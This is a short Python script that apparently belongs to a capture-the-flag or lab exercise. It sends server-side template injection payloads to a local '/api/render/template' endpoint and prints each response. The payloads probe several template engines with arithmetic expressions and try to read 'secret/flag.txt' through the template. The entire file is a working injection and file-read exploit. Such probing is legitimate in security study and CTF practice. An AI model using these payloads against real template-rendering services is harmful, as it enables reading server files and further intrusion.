import json, urllib.request, urllib.error

def post(path, obj):
    data = json.dumps(obj).encode()
    req = urllib.request.Request("http://127.0.0.1:8890" + path, data=data,
                                 headers={"Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

payloads = ["{{7*7}}", "{{7*'7'}}", "${7*7}", "#{7*7}", "<%= 7*7 %>",
            "{{len('abc')}}", "{{open('secret/flag.txt').read()}}",
            "{{open('secret/flag.txt').read()}}"]
for p in payloads:
    print(repr(p), "->", post("/api/render/template", {"template": p}))
